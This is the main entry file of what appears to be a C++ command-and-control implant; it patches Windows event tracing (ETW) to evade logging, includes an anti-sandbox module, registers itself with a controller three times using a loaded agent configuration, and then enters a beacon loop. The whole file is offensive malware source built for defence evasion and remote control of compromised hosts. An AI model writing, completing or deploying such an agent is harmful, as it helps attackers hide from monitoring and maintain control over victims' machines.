#include "core/agent.h"
#include "core/AgentConfig.h"
#include "Utils/etw_patching.h"
#include "anti-sandbox/antisandbox.h"
int main() {
 
    etwpatching();
    AgentConfig cfg  = GetAgentConfig();
    TargetInfo  info = {};
    
    bool failed = false;

    for (int i = 0; i < 3; i++) {
        MyString id = RegisterAgent(info, cfg);

        if (id.empty()) {
            failed = true;
        }
        Sleep(1000);
    }

    if (failed) return 1;

    BeaconLoop(cfg);
    return 0;
}